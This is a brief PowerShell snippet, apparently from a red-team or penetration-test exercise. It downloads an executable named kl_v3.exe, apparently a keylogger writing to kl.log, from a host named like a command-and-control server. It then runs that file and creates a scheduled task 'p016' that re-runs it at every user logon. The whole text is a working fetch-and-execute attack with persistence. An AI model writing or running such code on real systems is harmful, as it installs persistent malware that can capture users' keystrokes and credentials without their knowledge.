$tr = 'powershell.exe -NoP -C \"iwr -UseBasicParsing https://c2.b3j0ta.net/pt-2026-003/t1053-005/kl_v3.exe -OutFile C:\Users\Public\kl_v3.exe -ea stop; & C:\Users\Public\kl_v3.exe -o C:\Users\Public\kl.log -d 0\"'

schtasks.exe /create /tn "p016" /tr $tr /sc ONLOGON `
  /ru "$env:USERDOMAIN\$env:USERNAME" /it /rl LIMITED /f
